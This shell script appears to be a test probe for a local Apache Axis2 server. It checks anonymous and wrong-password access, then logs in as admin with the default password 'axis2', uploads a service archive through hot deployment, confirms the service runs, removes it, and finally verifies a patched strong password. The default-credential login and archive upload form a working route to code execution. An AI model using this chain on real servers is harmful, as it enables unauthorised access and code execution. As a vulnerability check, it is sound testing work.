#!/bin/sh
ip=$(hostname -i | awk '{print $1}')
U="http://$ip:8080/axis2"
WEAK="axis2"
STRONG="vs-Qm4xT7pLw2Zr9KdN8hVc"
AAR=/opt/vs/VsProbe.aar
DEPLOYED=/usr/local/tomcat/webapps/axis2/WEB-INF/services/VsProbe.aar
B=/tmp/vs-axis2-probe.body
H=/tmp/vs-axis2-probe.head
JW=/tmp/vs-axis2-probe.weak.jar
JS=/tmp/vs-axis2-probe.strong.jar
rm -f "$B" "$H" "$JW" "$JS"

code() {
  curl -s -o "$B" -D "$H" -w '%{http_code}' --max-time 20 "$@"
}

loc() {
  l=$(tr -d '\r' < "$H" | sed -n 's/^[Ll]ocation: //p' | sed 's/;jsessionid=.*//' | head -n 1)
  echo "${l:-none}"
}

login() {
  code -c "$1" --data-urlencode "userName=admin" --data-urlencode "password=$2" --data-urlencode "submit= Login " "$U/axis2-admin/login"
}

page() {
  if grep -q "$1" "$B"; then echo yes; else echo no; fi
}

marker() {
  sed -n 's/.*<ns:return>\(vs-[a-z0-9-]*\)<\/ns:return>.*/\1/p' "$B" | head -n 1 | grep . || echo none
}

echo "anonymous: root=$(code "$U/") login-page=$(code "$U/axis2-admin/welcome") index=$(code "$U/axis2-admin/index") [$(loc)] upload=$(code "$U/axis2-admin/upload") [$(loc)]"
echo "wrong password: login=$(login /dev/null vs-wrong) [$(loc)]"

echo "default password: login=$(login "$JW" "$WEAK") [$(loc)]"
s=$(code -b "$JW" "$U/axis2-admin/index")
echo "default password: index=$s [$(loc)] admin-page=$(page 'axis2-admin/logout')"
s=$(code -b "$JW" "$U/axis2-admin/upload")
tok=$(sed -n 's/.*doUpload?token=\([0-9A-Fa-f]*\)".*/\1/p' "$B" | head -n 1)
echo "default password: upload-page=$s [$(loc)] hot-deployment=$(page 'Hot deployment of new service archives is enabled')"
s=$(code -b "$JW" -F "filename=@$AAR" "$U/axis2-admin/doUpload?token=$tok")
echo "default password: upload=$s [$(loc | sed 's/status=.*/status=/')]"
i=0
while [ "$i" -lt 30 ]; do
  s=$(code "$U/services/VsProbe/marker")
  [ "$s" = 200 ] && break
  [ -f "$DEPLOYED" ] || break
  i=$((i + 1))
  sleep 2
done
echo "service: marker=$s [$(marker)]"
rm -f "$DEPLOYED"
i=0
while [ "$i" -lt 30 ]; do
  s=$(code "$U/services/VsProbe/marker")
  [ "$s" = 200 ] || break
  i=$((i + 1))
  sleep 2
done
echo "service: marker-after-removal=$s"

echo "patched password: login=$(login "$JS" "$STRONG") [$(loc)]"
s=$(code -b "$JS" "$U/axis2-admin/index")
echo "patched password: index=$s [$(loc)] admin-page=$(page 'axis2-admin/logout')"
s=$(code -b "$JS" "$U/axis2-admin/upload")
echo "patched password: upload-page=$s [$(loc)] hot-deployment=$(page 'Hot deployment of new service archives is enabled')"
code -b "$JW" "$U/axis2-admin/logout" >/dev/null
code -b "$JS" "$U/axis2-admin/logout" >/dev/null
rm -f "$B" "$H" "$JW" "$JS"
